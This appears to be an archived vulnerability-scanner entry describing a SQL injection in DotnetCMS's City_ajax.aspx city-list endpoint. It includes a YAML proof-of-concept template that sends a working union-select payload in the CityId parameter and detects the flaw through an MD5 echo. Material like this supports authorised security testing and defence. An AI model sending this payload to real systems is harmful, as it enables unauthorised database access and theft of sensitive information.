---
title: 'dotnetcms-sqli: DotnetCMS sqli'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DotnetCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dotnetcms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/1x8OGjNXu89cqAJ9HZP1M3P5bowpIeFtm69wRtjAZVKxmi19WW6RDqdNFHd9uzvl
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dotnetcms-sqli.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/dotnetcms-sqli.yml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dotnetcms-sqli.yaml
- https://cve.imfht.com/poc_detail/5c901a2391821122de7bdb530b91a0960bc55334
- https://www.ddosi.org/one-fox-v5/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/36642764
---

# dotnetcms-sqli: DotnetCMS sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1x8OGjNXu89cqAJ9HZP1M3P5bowpIeFtm69wRtjAZVKxmi19WW6RDqdNFHd9uzvl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DotnetCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DotnetCMS 城市列表接口存在SQL注入漏洞，攻击者可以通过构造恶意请求，执行任意SQL语句，从而获取数据库中的敏感信息。

## PoC

```yaml
id: dotnetcms-sqli

info:
  name: DotnetCMS sqli
  author: unkown
  severity: high
  description: |-
    DotnetCMS 城市列表接口存在SQL注入漏洞，攻击者可以通过构造恶意请求，执行任意SQL语句，从而获取数据库中的敏感信息。
  tags: dotnetcms,sqli
  created: 2023/06/23

set:
  r1: randomInt(800000000, 1000000000)
  r2: randomInt(1, 100)
rules:
  r0:
    request:
      method: GET
      path: /user/City_ajax.aspx
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /user/City_ajax.aspx?CityId={{r2}}'union%20select%20sys.fn_sqlvarbasetostr(HashBytes('MD5','{{r1}}')),2--
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(r1))))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dotnetcms-sqli-dotnetcms-sqli.yaml`](../../pocs/2025/2025_dotnetcms-sqli-dotnetcms-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dotnetcms-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dotnetcms-sqli.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/dotnetcms-sqli.yml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dotnetcms-sqli.yaml
- https://cve.imfht.com/poc_detail/5c901a2391821122de7bdb530b91a0960bc55334
- https://www.ddosi.org/one-fox-v5/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/36642764
